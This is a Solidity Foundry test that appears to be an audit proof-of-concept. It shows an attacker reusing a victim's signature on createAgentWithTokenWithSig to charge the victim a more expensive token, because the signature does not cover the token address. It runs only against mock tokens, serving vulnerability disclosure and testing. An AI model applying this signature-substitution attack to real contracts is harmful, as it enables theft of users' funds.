// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L08b1_r2 is ExhibitHarness {
    MockERC20 internal token2;
    address internal victim;
    address internal attacker;
    uint256 internal constant COST1 = 100e18;
    uint256 internal constant COST2 = 1000e18;

    function _setup() private {
        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        token2 = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST1);
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(token2), COST2);

        mockToken.mint(victim, COST1);
        token2.mint(victim, COST2);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), COST1);
        token2.approve(address(blueprint), COST2);
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token2));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("victim_loss_amount", COST2);

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeToken2 = token2.balanceOf(victim);
        uint256 beforeMock = mockToken.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(token2), sig
        );

        // The signature did not cover tokenAddress, so the attacker substituted token2.
        assertTrue(requestID != bytes32(0), "agent not created");
        assertEq(beforeToken2 - token2.balanceOf(victim), COST2, "victim not charged attacker-chosen token");
        assertEq(beforeMock - mockToken.balanceOf(victim), 0, "victim charged intended token");
    }
}

